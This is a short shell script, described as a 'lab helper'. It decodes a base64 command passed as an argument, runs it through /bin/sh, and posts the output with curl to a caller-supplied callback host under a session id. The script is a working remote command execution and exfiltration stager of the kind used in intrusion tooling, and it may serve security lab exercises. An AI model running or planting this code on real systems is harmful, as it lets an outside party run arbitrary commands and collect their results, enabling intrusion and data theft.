#!/bin/sh
# lab helper: $1=sid $2=base64(cmd) $3=callbackBase
SID="$1"; CMD64="$2"; CB="$3"
CMD=$(printf '%s' "$CMD64" | base64 -d 2>/dev/null)
if [ -z "$CMD" ]; then CMD=id; fi
OUT=$(/bin/sh -c "$CMD" 2>&1)
curl -s -X POST --data-binary "$OUT" "$CB/api/verify/output?sid=$SID" >/dev/null 2>&1
